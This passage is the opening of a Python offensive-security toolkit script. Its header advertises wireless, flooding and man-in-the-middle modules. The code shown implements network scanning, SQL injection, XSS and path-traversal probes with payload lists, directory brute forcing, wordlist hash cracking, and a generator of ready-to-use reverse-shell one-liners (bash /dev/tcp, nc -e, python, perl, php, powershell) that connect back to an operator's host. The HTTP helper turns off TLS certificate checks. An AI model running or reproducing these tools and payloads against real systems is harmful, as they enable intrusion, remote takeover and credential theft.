#!/usr/bin/env python3
# cyberkit.py - single-file offensive security toolkit with a curses TUI.
# Python 3.8+. No pip install. Runs in any ANSI terminal, including Termux.
#
#   python3 cyberkit.py                 # launch the app UI
#   python3 cyberkit.py portscan host=10.0.0.1 ports=1-1024
#   python3 cyberkit.py sqli url="http://t/?id=1"
#   python3 cyberkit.py --list
#
# v3.8: 85 modules. The gguf models can be embedded in this file (bundle command),
# so a copy of the toolkit carries a working offline AI. A visible tab bar gives
# every feature group its own tab
# (ALL/AI/NET/RECN/WEB/CRYP/EXPL/WIFI/MITM/ATK/BT/IOT/FLIP/LAB, switched with
# ^B/^N or F3/^T) over recon + web + crypto + wireless (monitor mode, deauth, EAPOL
# capture, PMKID/handshake crack, WPS, stored keys, evil twin, real soft AP) + mitm
# (arp, dns) + assault (http/slowloris/tls/syn, desync, cache poison, waf evade,
# brute, sqli dump) + bluetooth (bonded recon, pair/connect, BLE spam, adapter power)
# + smart devices (TV discovery, Roku/Samsung/LG/ADB control, wake-on-lan)
# + flipper suite (real IR blaster, .sub/.rfid/.nfc/.ibtn codecs, NDEF, DuckyScript,
# gpio map) + coder135, a local gguf operator assistant that explains modules and
# turns plain language into exact module calls, + omni core (persistent sqlite
# memory, editable persona, knowledge ingestion, ChatML training export, vision
# projector) + lab (static script scanner, combo parser, phone normalizer).
# Hardware-backed where the phone has
# it; offline codecs elsewhere.
# Raw-socket modules re-exec themselves through su so they run as root without
# elevating the whole app. Every module carries a HELP entry shown in the UI.
# The lab tab never executes or extracts the untrusted scripts it inspects.
#
# Every tool is implemented here. No stubs.

import curses
import ast
import atexit
import base64
import binascii
import concurrent.futures
import hashlib
import hmac
import http.client
import http.server
import ipaddress
import json
import math
import os
import queue
import random
import re
import shutil
import shlex
import socket
import sqlite3
import ssl
import string
import struct
import subprocess
import sys
import textwrap
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile

UA = "Mozilla/5.0 (X11; Linux x86_64) cyberkit/3.8"

# --------------------------------------------------------------------------------------
# embedded wordlists
# --------------------------------------------------------------------------------------
SUBDOMAINS = [
    "www", "mail", "ftp", "admin", "api", "dev", "test", "blog", "shop", "cdn",
    "ns1", "ns2", "mx", "vpn", "portal", "app", "staging", "git", "dns", "smtp",
    "webmail", "remote", "db", "sql", "proxy", "secure", "login", "cpanel",
    "autodiscover", "intranet", "support", "status", "assets", "static", "media",
    "beta", "demo", "old", "new", "blog", "forum", "help", "docs", "wiki",
]
DIRS = [
    "admin", "login", "index.php", "index.html", "robots.txt", ".env", ".git/config",
    "backup", "backup.zip", "backup.sql", "config", "config.php", "wp-admin",
    "wp-login.php", "phpmyadmin", "api", "uploads", "images", "css", "js",
    "server-status", ".htaccess", "db.sql", "dump.sql", "test", "dev", "old",
    "private", ".well-known/security.txt", "console", "actuator", "swagger.json",
    "graphql", "adminer.php", "phpinfo.php", ".DS_Store", "web.config",
]
DEFAULT_WORDLIST = ["password", "123456", "12345678", "123456789", "qwerty", "abc123",
                    "letmein", "admin", "welcome", "monkey", "dragon", "111111",
                    "iloveyou", "trustno1", "sunshine", "master", "shadow", "123123"]
SQLI_ERRORS = [
    "you have an error in your sql syntax", "warning: mysql", "unclosed quotation",
    "quoted string not properly terminated", "microsoft ole db", "odbc sql",
    "pg_query", "sqlite", "syntax error at or near", "ora-00933", "ora-01756",
    "sqlstate", "mysql_fetch", "supplied argument is not a valid mysql",
]
LFI_PAYLOADS = [
    "../../../../../../etc/passwd", "....//....//....//etc/passwd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd",
    "..\\..\\..\\..\\windows\\win.ini", "php://filter/convert.base64-encode/resource=index.php",
]
SQLI_ERROR_PAYLOADS = ["'", "\"", "')", "\"", "' OR '1'='1", "1'", "\\"]
SQLI_TIME_PAYLOADS = [
    "' OR SLEEP(4)-- -", "\" OR SLEEP(4)-- -", "'; WAITFOR DELAY '0:0:4'-- -",
    "1' AND SLEEP(4)-- -", "' OR pg_sleep(4)-- -",
]
XSS_PAYLOADS = [
    "<script>alert(1)</script>", "\"><svg onload=alert(1)>", "'><img src=x onerror=alert(1)>",
    "javascript:alert(1)", "<body onload=alert(1)>",
]

# --------------------------------------------------------------------------------------
# DNS client (stdlib)
# --------------------------------------------------------------------------------------
QTYPES = {"A": 1, "NS": 2, "CNAME": 5, "SOA": 6, "MX": 15, "TXT": 16, "AAAA": 28, "AXFR": 252}

def _dns_encode_name(name):
    parts = [p for p in name.strip(".").split(".") if p]
    out = b""
    for p in parts:
        b = p.encode("idna") if any(ord(c) > 127 for c in p) else p.encode()
        out += bytes([len(b)]) + b
    return out + b"\x00"

def _dns_read_name(data, off):
    labels, jumped, orig, hops = [], False, off, 0
    while True:
        if off >= len(data):
            break
        ln = data[off]
        if ln == 0:
            off += 1
            break
        if ln & 0xC0 == 0xC0:
            ptr = ((ln & 0x3F) << 8) | data[off + 1]
            if not jumped:
                orig, jumped = off + 2, True
            off = ptr
            hops += 1
            if hops > 50:
                break
            continue
        off += 1
        labels.append(data[off:off + ln].decode("latin1"))
        off += ln
    return ".".join(labels), (orig if jumped else off)

def dns_query(domain, qtype="A", server="8.8.8.8", timeout=4.0):
    qtype_num = QTYPES.get(qtype.upper(), 1)
    tid = random.randint(0, 0xFFFF)
    header = struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    question = _dns_encode_name(domain) + struct.pack("!HH", qtype_num, 1)
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.settimeout(timeout)
    try:
        sock.sendto(header + question, (server, 53))
        data, _ = sock.recvfrom(4096)
    finally:
        sock.close()
    if len(data) < 12:
        return []
    ancount = struct.unpack("!H", data[6:8])[0]
    qd = struct.unpack("!H", data[4:6])[0]
    off = 12
    for _ in range(qd):
        _, off = _dns_read_name(data, off)
        off += 4
    results = []
    for _ in range(ancount):
        _, off = _dns_read_name(data, off)
        if off + 10 > len(data):
            break
        rtype, rclass, ttl, rdlen = struct.unpack("!HHIH", data[off:off + 10])
        off += 10
        rdata = data[off:off + rdlen]
        base = off
        off += rdlen
        if rtype == 1 and rdlen == 4:
            results.append(("A", "%d.%d.%d.%d" % tuple(rdata)))
        elif rtype == 28 and rdlen == 16:
            results.append(("AAAA", ":".join("%02x%02x" % (rdata[i], rdata[i + 1]) for i in range(0, 16, 2))))
        elif rtype in (2, 5):
            v, _ = _dns_read_name(data, base)
            results.append(("NS" if rtype == 2 else "CNAME", v))
        elif rtype == 15 and rdlen >= 3:
            pref = struct.unpack("!H", rdata[:2])[0]
            v, _ = _dns_read_name(data, base + 2)
            results.append(("MX", "%d %s" % (pref, v)))
        elif rtype == 16:
            txt = ""
            i = 0
            while i < len(rdata):
                ln = rdata[i]
                txt += rdata[i + 1:i + 1 + ln].decode("latin1", "replace")
                i += 1 + ln
            results.append(("TXT", txt))
        else:
            results.append((qtype.upper(), rdata.hex()))
    return results

# --------------------------------------------------------------------------------------
# HTTP helper
# --------------------------------------------------------------------------------------
def http_req(url, method="GET", data=None, headers=None, timeout=10, redirects=True):
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    hdrs = {"User-Agent": UA}
    if headers:
        hdrs.update(headers)
    req = urllib.request.Request(url, data=data, method=method, headers=hdrs)
    if not redirects:
        class NoRedirect(urllib.request.HTTPRedirectHandler):
            def redirect_request(self, *a, **k):
                return None
        opener = urllib.request.build_opener(NoRedirect, urllib.request.HTTPSHandler(context=ctx))
    else:
        opener = urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx))
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read(65536), r.geturl()
    except urllib.error.HTTPError as e:
        try:
            body = e.read(65536)
        except Exception:
            body = b""
        return e.code, dict(e.headers), body, url
    except Exception as e:
        return None, {}, b"", str(e)

# --------------------------------------------------------------------------------------
# tools
# --------------------------------------------------------------------------------------
def t_portscan(cfg, emit):
    host = cfg.get("host", "").strip()
    ports_s = cfg.get("ports", "1-1024").strip()
    threads = max(1, min(512, int(cfg.get("threads", "150") or 150)))
    try:
        ip = socket.gethostbyname(host)
    except Exception as e:
        emit("resolve failed: %s" % e, "err"); return
    emit("target %s -> %s" % (host, ip), "info")
    if "-" in ports_s:
        a, b = ports_s.split("-", 1)
        ports = list(range(int(a), int(b) + 1))
    else:
        ports = [int(p) for p in ports_s.split(",") if p.strip().isdigit()]
    emit("scanning %d ports, %d workers" % (len(ports), threads), "info")
    opened = []
    def check(p):
        s = socket.socket()
        s.settimeout(1.0)
        try:
            if s.connect_ex((ip, p)) == 0:
                try:
                    name = socket.getservbyport(p)
                except Exception:
                    name = "?"
                return p, name
            return None
        except Exception:
            return None
        finally:
            s.close()
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
        for res in ex.map(check, ports):
            if res:
                opened.append(res)
                emit("OPEN %5d  %s" % res, "ok")
    emit("done. %d open / %d scanned" % (len(opened), len(ports)), "info")

def t_banner(cfg, emit):
    host = cfg.get("host", "").strip()
    port = int(cfg.get("port", "80") or 80)
    emit("banner grab %s:%d" % (host, port), "info")
    try:
        s = socket.create_connection((host, port), timeout=6)
    except Exception as e:
        emit("connect failed: %s" % e, "err"); return
    try:
        if port in (80, 8080, 8000, 443, 8443):
            s.sendall(("HEAD / HTTP/1.0\r\nHost: %s\r\n\r\n" % host).encode())
        else:
            s.sendall(b"\r\n")
        s.settimeout(4)
        buf = b""
        try:
            while len(buf) < 4096:
                chunk = s.recv(1024)
                if not chunk:
                    break
                buf += chunk
        except (socket.timeout, ConnectionResetError, OSError):
            pass
        text = buf.decode("latin1", "replace")
        if not text:
            emit("no banner", "err")
        for line in text.splitlines()[:30]:
            emit(line.rstrip(), "ok")
        low = text.lower()
        for sig, svc in [("ssh", "SSH"), ("ftp", "FTP"), ("smtp", "SMTP"), ("mysql", "MySQL"),
                         ("http/", "HTTP"), ("redis", "Redis"), ("rdp", "RDP"), ("svn", "SVN")]:
            if sig in low:
                emit("fingerprint: %s" % svc, "info"); break
    finally:
        s.close()

def t_ssl(cfg, emit):
    host = cfg.get("host", "").strip()
    port = int(cfg.get("port", "443") or 443)
    emit("tls cert %s:%d" % (host, port), "info")
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    cert = None
    try:
        with socket.create_connection((host, port), timeout=8) as raw:
            with ctx.wrap_socket(raw, server_hostname=host) as ss:
                emit("protocol: %s" % ss.version(), "ok")
                emit("cipher: %s" % (ss.cipher()[0] if ss.cipher() else "?"), "ok")
                der = ss.getpeercert(binary_form=True)
    except Exception as e:
        emit("tls failed: %s" % e, "err"); return
    if der:
        try:
            import tempfile
            path = os.path.join(tempfile.gettempdir(), "ck_cert.pem")
            with open(path, "w") as f:
                f.write(ssl.DER_cert_to_PEM_cert(der))
            cert = ssl._ssl._test_decode_cert(path)
        except Exception as e:
            emit("decode failed: %s" % e, "err")
    if not cert:
        emit("no parseable cert", "err"); return
    def show(d, ind=0):
        pad = "  " * ind
        for k, v in d.items():
            if isinstance(v, (tuple, list)):
                for item in v:
                    if isinstance(item, tuple):
                        if len(item) == 2 and all(isinstance(x, str) for x in item):
                            emit(pad + "%s: %s=%s" % (k, item[0], item[1]), "out")
                        else:
                            emit(pad + "%s: %s" % (k, " ".join(str(x) for x in item)), "out")
                    elif isinstance(item, dict):
                        show(item, ind + 1)
                    else:
                        emit(pad + "%s: %s" % (k, item), "out")
            else:
                emit(pad + "%s: %s" % (k, v), "out")
    show(cert)

def t_http(cfg, emit):
    url = cfg.get("url", "").strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    emit("fetching %s" % url, "info")
    status, headers, body, final = http_req(url)
    if status is None:
        emit("failed: %s" % final, "err"); return
    emit("status: %s" % status, "ok")
    emit("final: %s" % final, "info")
    for k, v in headers.items():
        emit("  %s: %s" % (k, v), "out")
    emit("-- body head (%d bytes) --" % len(body), "info")
    for line in body.decode("utf-8", "replace").splitlines()[:15]:
        emit("  " + line.rstrip(), "out")

def t_headers_audit(cfg, emit):
    url = cfg.get("url", "").strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    status, headers, body, final = http_req(url)
    if status is None:
        emit("failed: %s" % final, "err"); return
    h = {k.lower(): v for k, v in headers.items()}
    emit("status %s  %s" % (status, final), "info")
    checks = {
        "strict-transport-security": "HSTS missing (MITM downgrade risk)",
        "content-security-policy": "CSP missing (XSS mitigation)",
        "x-frame-options": "clickjacking - X-Frame-Options missing",
        "x-content-type-options": "MIME sniffing - X-Content-Type-Options missing",
        "referrer-policy": "Referrer-Policy missing",
        "permissions-policy": "Permissions-Policy missing",
        "cross-origin-opener-policy": "COOP missing",
    }
    missing = 0
    for k, msg in checks.items():
        if k in h:
            emit("[OK] %s: %s" % (k, h[k][:80]), "ok")
        else:
            missing += 1
            emit("[!!] %s" % msg, "err")
    for leak in ("server", "x-powered-by", "x-aspnet-version", "x-generator"):
        if leak in h:
            emit("[LEAK] %s: %s" % (leak, h[leak]), "info")
    if "access-control-allow-origin" in h:
        acao = h["access-control-allow-origin"]
        if acao == "*":
            emit("[CORS] wildcard origin - may be exploitable with credentials", "info")
        else:
            emit("[CORS] %s" % acao, "out")
    emit("%d security headers missing" % missing, "info")

def t_methods(cfg, emit):
    url = cfg.get("url", "").strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    emit("method probe %s" % url, "info")
    status, headers, body, final = http_req(url, method="OPTIONS")
    h = {k.lower(): v for k, v in headers.items()}
    emit("OPTIONS -> %s" % status, "info")
    if "allow" in h:
        emit("Allow: %s" % h["allow"], "ok")
        for m in h["allow"].split(","):
            if m.strip().upper() in ("PUT", "DELETE", "TRACE", "CONNECT", "PATCH"):
                emit("[RISK] %s enabled" % m.strip(), "err")
    else:
        emit("no Allow header", "err")
    for m in ("TRACE", "PUT", "DELETE", "PATCH"):
        st, hd, bd, f = http_req(url, method=m)
        tag = "ok" if st and st < 400 else "out"
        emit("%-7s -> %s" % (m, st), tag)

def t_sqli(cfg, emit):
    url = cfg.get("url", "").strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    emit("sqli probe %s" % url, "info")
    emit("--- error-based ---", "info")
    hits = 0
    for p in SQLI_ERROR_PAYLOADS:
        u = url + urllib.parse.quote(p)
        status, headers, body, final = http_req(u)
        text = body.decode("utf-8", "replace").lower()
        for err in SQLI_ERRORS:
            if err in text:
                hits += 1
                emit("[HIT] payload %r -> %s" % (p, err), "ok"); break
    if not hits:
        emit("no error signatures reflected", "out")
    emit("--- time-based (4s sleep) ---", "info")
    base_t = time.time(); http_req(url + urllib.parse.quote("1")); base = time.time() - base_t
    emit("baseline response: %.2fs" % base, "out")
    for p in SQLI_TIME_PAYLOADS:
        u = url + urllib.parse.quote(p)
        t0 = time.time(); http_req(u, timeout=12); dt = time.time() - t0
        if dt - base >= 3.5:
            emit("[HIT] payload %r -> %.2fs (blind delay confirmed)" % (p, dt), "ok")
        else:
            emit("[--] %r -> %.2fs" % (p, dt), "out")
    emit("done. %d error hits" % hits, "info")

def t_xss(cfg, emit):
    url = cfg.get("url", "").strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    emit("xss probe %s" % url, "info")
    hits = 0
    for p in XSS_PAYLOADS:
        u = url + urllib.parse.quote(p)
        status, headers, body, final = http_req(u)
        text = body.decode("utf-8", "replace")
        if p in text:
            hits += 1
            emit("[REFLECTED] %r" % p, "ok")
        else:
            emit("[--] %r not reflected" % p, "out")
        ctype = {k.lower(): v for k, v in headers.items()}.get("content-type", "")
        if "text/html" not in ctype:
            emit("  note: content-type=%s (reflection less exploitable)" % ctype, "info")
    emit("done. %d reflected" % hits, "info")

def t_lfi(cfg, emit):
    url = cfg.get("url", "").strip()
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    emit("path traversal / lfi probe %s" % url, "info")
    hits = 0
    for p in LFI_PAYLOADS:
        u = url + urllib.parse.quote(p)
        status, headers, body, final = http_req(u)
        text = body.decode("utf-8", "replace")
        if "root:x:0:0" in text or "[extensions]" in text:
            hits += 1
            emit("[HIT] %r -> file contents returned" % p, "ok")
        else:
            emit("[--] %s -> %s (%d bytes)" % (p, status, len(body)), "out")
    emit("done. %d hits" % hits, "info")

def t_jwt(cfg, emit):
    tok = cfg.get("token", "").strip()
    parts = tok.split(".")
    if len(parts) != 3:
        emit("not a JWT (need 3 dot parts, got %d)" % len(parts), "err"); return
    def dec(seg):
        seg += "=" * (-len(seg) % 4)
        return json.loads(base64.urlsafe_b64decode(seg))
    try:
        header = dec(parts[0])
        payload = dec(parts[1])
    except Exception as e:
        emit("decode failed: %s" % e, "err"); return
    emit("-- header --", "info")
    emit(json.dumps(header, indent=2), "ok")
    emit("-- payload --", "info")
    emit(json.dumps(payload, indent=2), "ok")
    alg = str(header.get("alg", "")).lower()
    if alg == "none":
        emit("[CRITICAL] alg=none - unsigned token accepted?", "err")
    if "exp" in payload:
        rem = payload["exp"] - time.time()
        emit("exp: %s (%s)" % (time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(payload["exp"])),
                               "expired" if rem < 0 else "%ds left" % rem), "info")
    if "iat" in payload:
        emit("iat: %s" % time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime(payload["iat"])), "info")
    emit("signature segment: %d chars" % len(parts[2]), "out")

def t_takeover(cfg, emit):
    domain = cfg.get("domain", "").strip()
    emit("subdomain takeover check %s" % domain, "info")
    try:
        cnames = dns_query(domain, "CNAME")
    except Exception as e:
        emit("cname lookup failed: %s" % e, "err"); return
    if not cnames:
        emit("no CNAME - not a classic takeover candidate", "out")
        return
    for _, target in cnames:
        emit("CNAME -> %s" % target, "ok")
        try:
            ip = socket.gethostbyname(target)
            emit("  resolves -> %s (live)" % ip, "out")
        except Exception:
            emit("  [SUSPECT] target does not resolve - dangling CNAME", "err")

def t_axfr(cfg, emit):
    domain = cfg.get("domain", "").strip()
    ns = cfg.get("ns", "").strip()
    if not ns:
        try:
            recs = dns_query(domain, "NS")
            ns = recs[0][1] if recs else ""
        except Exception:
            ns = ""
    if not ns:
        emit("no NS found", "err"); return
    emit("AXFR %s @ %s" % (domain, ns), "info")
    try:
        ip = socket.gethostbyname(ns)
    except Exception as e:
        emit("ns resolve failed: %s" % e, "err"); return
    tid = random.randint(0, 0xFFFF)
    q = struct.pack("!HHHHHH", tid, 0x0000, 1, 0, 0, 0) + \
        _dns_encode_name(domain) + struct.pack("!HH", 252, 1)
    try:
        s = socket.create_connection((ip, 53), timeout=8)
        s.sendall(struct.pack("!H", len(q)) + q)
        s.settimeout(8)
        data = b""
        try:
            while len(data) < 3:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
            if len(data) < 2:
                emit("empty response", "err"); return
            ln = struct.unpack("!H", data[:2])[0]
            body = data[2:2 + ln]
            rcode = body[3] & 0x0F if len(body) > 3 else -1
            an = struct.unpack("!H", body[6:8])[0] if len(body) >= 8 else 0
            if rcode == 0 and an > 0:
                emit("[VULN] zone transfer allowed, %d records in first packet" % an, "ok")
            else:
                emit("AXFR refused (rcode=%d, answers=%d)" % (rcode, an), "out")
        finally:
            s.close()
    except Exception as e:
        emit("axfr failed: %s" % e, "err")

def t_hashid(cfg, emit):
    h = cfg.get("hash", "").strip()
    emit("hash length: %d" % len(h), "info")
    algo = {32: "md5", 40: "sha1", 64: "sha256", 128: "sha512"}.get(len(h))
    if algo:
        emit("likely: %s" % algo, "ok")
    else:
        emit("unknown length - not md5/sha1/sha256/sha512", "err")
    if h.startswith("$2"):
        emit("looks like bcrypt", "ok")
    if h.startswith("$argon"):
        emit("looks like argon2", "ok")
    if h.startswith("$6$"):
        emit("looks like sha512-crypt", "ok")
    try:
        int(h, 16)
        emit("charset: hex", "out")
    except ValueError:
        emit("charset: non-hex", "out")

def t_hashcrack(cfg, emit):
    h = cfg.get("hash", "").strip().lower()
    wl_path = cfg.get("wordlist", "").strip()
    algo = {32: "md5", 40: "sha1", 64: "sha256", 128: "sha512"}.get(len(h))
    if not algo:
        emit("unsupported hash length %d" % len(h), "err"); return
    words = DEFAULT_WORDLIST
    if wl_path and os.path.isfile(wl_path):
        fh = open(wl_path, "r", errors="ignore")
        words = (w.strip() for w in fh)
    emit("cracking %s with %s" % (algo, wl_path or "builtin list"), "info")
    n = 0
    for w in words:
        if not w:
            continue
        n += 1
        if hashlib.new(algo, w.encode()).hexdigest() == h:
            emit("FOUND: %s" % w, "ok")
            if wl_path and os.path.isfile(wl_path):
                fh.close()
            return
        if n % 50000 == 0:
            emit("... %d tried" % n, "out")
    if wl_path and os.path.isfile(wl_path):
        fh.close()
    emit("not found after %d candidates" % n, "err")

def t_hashgen(cfg, emit):
    text = cfg.get("text", "")
    emit("hashes of %r" % text, "info")
    raw = text.encode()
    for algo in ("md5", "sha1", "sha224", "sha256", "sha384", "sha512", "blake2b", "sha3_256"):
        emit("%-10s %s" % (algo, hashlib.new(algo, raw).hexdigest()), "ok")

def t_encode(cfg, emit):
    mode = (cfg.get("mode", "b64e") or "b64e").lower()
    text = cfg.get("text", "")
    try:
        if mode == "b64e":
            emit(base64.b64encode(text.encode()).decode(), "ok")
        elif mode == "b64d":
            emit(base64.b64decode(text.encode()).decode("utf-8", "replace"), "ok")
        elif mode == "hexe":
            emit(text.encode().hex(), "ok")
        elif mode == "hexd":
            emit(bytes.fromhex(text).decode("utf-8", "replace"), "ok")
        elif mode == "urle":
            emit(urllib.parse.quote(text), "ok")
        elif mode == "urld":
            emit(urllib.parse.unquote(text), "ok")
        elif mode == "rot13":
            import codecs
            emit(codecs.encode(text, "rot13"), "ok")
        elif mode == "bin":
            emit(" ".join(format(b, "08b") for b in text.encode()), "ok")
        else:
            emit("unknown mode: %s" % mode, "err")
    except Exception as e:
        emit("error: %s" % e, "err")

def t_rot(cfg, emit):
    text = cfg.get("text", "")
    emit("all caesar shifts of %r" % text, "info")
    for shift in range(1, 26):
        out = []
        for c in text:
            if c.isupper():
                out.append(chr((ord(c) - 65 - shift) % 26 + 65))
            elif c.islower():
                out.append(chr((ord(c) - 97 - shift) % 26 + 97))
            else:
                out.append(c)
        tag = "ok" if shift == 13 else "out"
        emit("rot%-2d  %s" % (shift, "".join(out)), tag)

def t_xor(cfg, emit):
    text = cfg.get("text", "")
    key_s = cfg.get("key", "").strip()
    raw = text.encode()
    if key_s:
        try:
            key = bytes.fromhex(key_s) if all(ch in "0123456789abcdefABCDEF" for ch in key_s) and len(key_s) % 2 == 0 else key_s.encode()
        except Exception:
            key = key_s.encode()
        out = bytes(b ^ key[i % len(key)] for i, b in enumerate(raw))
        emit("xor output (hex): %s" % out.hex(), "ok")
        emit("xor output (raw): %r" % out, "out")
    else:
        emit("no key given - brute single-byte", "info")
        for k in range(256):
            out = bytes(b ^ k for b in raw)
            printable = sum(32 <= c < 127 for c in out)
            if printable >= max(1, int(len(out) * 0.85)):
                emit("key=0x%02x (%r): %s" % (k, chr(k) if 32 <= k < 127 else ".", out.decode("latin1")), "ok")

def t_passgen(cfg, emit):
    n = max(1, min(500, int(cfg.get("count", "10") or 10)))
    length = max(4, min(128, int(cfg.get("length", "16") or 16)))
    charset = string.ascii_letters + string.digits + "!@#$%^&*()-_=+[]{}"
    emit("generating %d passwords, %d chars" % (n, length), "info")
    for _ in range(n):
        emit("".join(random.SystemRandom().choice(charset) for _ in range(length)), "ok")

def t_wordlist(cfg, emit):
    charset = cfg.get("charset", "abc012") or "abc012"
    lo = max(1, int(cfg.get("min", "1") or 1))
    hi = max(lo, min(lo + 5, int(cfg.get("max", "3") or 3)))
    out_path = cfg.get("output", "").strip()
    import itertools
    count = 0
    lines = []
    for L in range(lo, hi + 1):
        for tup in itertools.product(charset, repeat=L):
            lines.append("".join(tup))
            count += 1
            if count >= 250000:
                break
        if count >= 250000:
            break
    if out_path:
        with open(out_path, "w") as f:
            f.write("\n".join(lines))
        emit("wrote %d words -> %s" % (len(lines), out_path), "ok")
    else:
        for w in lines[:200]:
            emit(w, "out")
        emit("... %d words (set output= to save all)" % len(lines), "info")

PAYLOADS = {
    "bash": "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1",
    "python": ("python3 -c 'import socket,subprocess,os;s=socket.socket();"
               "s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);"
               "os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
               "subprocess.call([\"/bin/sh\",\"-i\"])'"),
    "perl": ("perl -e 'use Socket;$i=\"{lhost}\";$p={lport};"
             "socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));"
             "connect(S,sockaddr_in($p,inet_aton($i)));"
             "STDIN->fdopen(S,\"r\");$~->fdopen(S,\"w\");system(\"sh -i\");'"),
    "php": "php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "nc": "nc -e /bin/sh {lhost} {lport}",
    "powershell": ("powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});"
                   "$s=$c.GetStream();[byte[]]$b=0..65535|%{0};"
                   "while(($i=$s.Read($b,0,$b.Length)) -ne 0){"
                   "$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);"
                   "$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';"
                   "$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length)}\""),
}

def t_payload(cfg, emit):
    lhost = cfg.get("lhost", "10.0.0.1").strip()
    lport = cfg.get("lport", "4444").strip()
    which = (cfg.get("type", "all") or "all").lower()
    emit("reverse shells -> %s:%s" % (lhost, lport), "info")
    keys = list(PAYLOADS) if which == "all" else [which]
    for k in keys:
        if k not in PAYLOADS:
            emit("unknown type %s" % k, "err"); continue
        emit("", "out")
        emit("[%s]" % k, "info")
        emit(PAYLOADS[k].format(lhost=lhost, lport=lport), "ok")
    emit("", "out")
    emit("listen: nc -lvnp %s" % lport, "info")

def t_dirbrute(cfg, emit):
    base = cfg.get("url", "").strip()
    if not base.startswith(("http://", "https://")):
        base = "http://" + base
    base = base.rstrip("/")
    wl_path = cfg.get("wordlist", "").strip()
    words = DIRS
    if wl_path and os.path.isfile(wl_path):
        with open(wl_path, "r", errors="ignore") as f:
            words = [w.strip() for w in f if w.strip()]
    emit("bruteforcing %s (%d paths)" % (base, len(words)), "info")
    found = 0
    def probe(p):
        st, hd, bd, f = http_req("%s/%s" % (base, p), timeout=8)
        return "%s/%s" % (base, p), st, len(bd) if bd else 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=30) as ex:
        for res in ex.map(probe, words):
            if res[1] and res[1] not in (404,):
                found += 1
                emit("%3d  %-8d %s" % (res[1], res[2], res[0]), "ok" if res[1] < 400 else "out")
    emit("done. %d paths hit" % found, "info")

def t_fuzz(cfg, emit):
    url = cfg.get("url", "").strip()
    wl_path = cfg.get("wordlist", "").strip()
    if "FUZZ" not in url:
        emit("url must contain FUZZ placeholder", "err"); return
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    words = DIRS
    if wl_path and os.path.isfile(wl_path):
        with open(wl_path, "r", errors="ignore") as f:
            words = [w.strip() for w in f if w.strip()]
    emit("fuzzing %s (%d words)" % (url, len(words)), "info")
    sizes = {}
    for w in words:
        u = url.replace("FUZZ", urllib.parse.quote(w))
        st, hd, bd, f = http_req(u, timeout=8)
        sizes.setdefault(st, 0)
        sizes[st] += 1
        if st and st not in (404,):
            emit("%s  %-8d %s" % (st, len(bd) if bd else 0, u), "ok" if st < 400 else "out")
    emit("status histogram: %s" % sizes, "info")

def t_whois(cfg, emit):
    domain = cfg.get("domain", "").strip()
    emit("whois %s" % domain, "info")
    def query(server, q):
        s = socket.socket()
        s.settimeout(8)
        try:
            s.connect((server, 43))
            s.sendall((q + "\r\n").encode())
            buf = b""
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                buf += chunk
            return buf.decode("latin1", "replace")
        finally:
            s.close()
    try:
        iana = query("whois.iana.org", domain)
    except Exception as e:
        emit("iana failed: %s" % e, "err"); return
    refer = None
    for line in iana.splitlines():
        if line.lower().startswith("refer:"):
            refer = line.split(":", 1)[1].strip(); break
    text = iana
    if refer:
        try:
            text = query(refer, domain)
        except Exception as e:
            emit("referral failed: %s" % e, "err")
    for line in text.splitlines():
        if line.strip() and not line.startswith("%"):
            emit(line.rstrip(), "out")

def t_reverseip(cfg, emit):
    ip = cfg.get("ip", "").strip()
    emit("reverse lookup %s" % ip, "info")
    try:
        host, aliases, addrs = socket.gethostbyaddr(ip)
        emit("PTR: %s" % host, "ok")
        for a in aliases:
            emit("alias: %s" % a, "out")
        for a in addrs:
            emit("addr: %s" % a, "out")
    except Exception as e:
        emit("no PTR: %s" % e, "err")

def t_cidr(cfg, emit):
    cidr = cfg.get("cidr", "").strip()
    ports_s = cfg.get("ports", "").strip()
    threads = max(1, min(256, int(cfg.get("threads", "64") or 64)))
    try:
        net = ipaddress.ip_network(cidr, strict=False)
    except Exception as e:
        emit("bad cidr: %s" % e, "err"); return
    hosts = list(net.hosts())
    if len(hosts) > 4096:
        emit("network too large (%d hosts) - use a smaller range" % len(hosts), "err"); return
    emit("%s -> %d hosts" % (net, len(hosts)), "info")
    ports = [int(p) for p in ports_s.split(",") if p.strip().isdigit()] if ports_s else []
    def check(h):
        ip = str(h)
        if not ports:
            try:
                socket.gethostbyaddr(ip)
                return ip, "PTR"
            except Exception:
                return None
        for p in ports:
            s = socket.socket(); s.settimeout(0.8)
            try:
                if s.connect_ex((ip, p)) == 0:
                    return ip, p
            except Exception:
                pass
            finally:
                s.close()
        return None
    with concurrent.futures.ThreadPoolExecutor(max_workers=threads) as ex:
